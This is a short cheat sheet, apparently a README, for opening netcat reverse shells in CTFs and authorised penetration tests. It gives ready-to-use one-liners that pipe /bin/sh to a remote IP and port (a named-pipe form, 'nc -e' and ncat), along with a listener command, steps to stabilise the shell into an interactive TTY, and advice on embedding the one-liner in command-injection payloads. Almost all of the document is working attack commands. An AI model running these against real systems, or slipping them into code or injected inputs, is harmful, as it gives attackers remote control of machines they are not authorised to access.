# Netcat Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Most boxes ship a netcat build compiled without `-e`, so the named-pipe method is the one you will reach for most.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the matching line on the target.

Named pipe, works without `-e`:

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc IP PORT >/tmp/f
```

If the build has `-e`:

```bash
nc -e /bin/sh IP PORT
```

If `ncat` is present:

```bash
ncat IP PORT -e /bin/bash
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection use

This is what a language injection shells out to when it fires a reverse shell. The named-pipe form is the one to embed, since it needs no `-e`:

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc IP PORT >/tmp/f
```
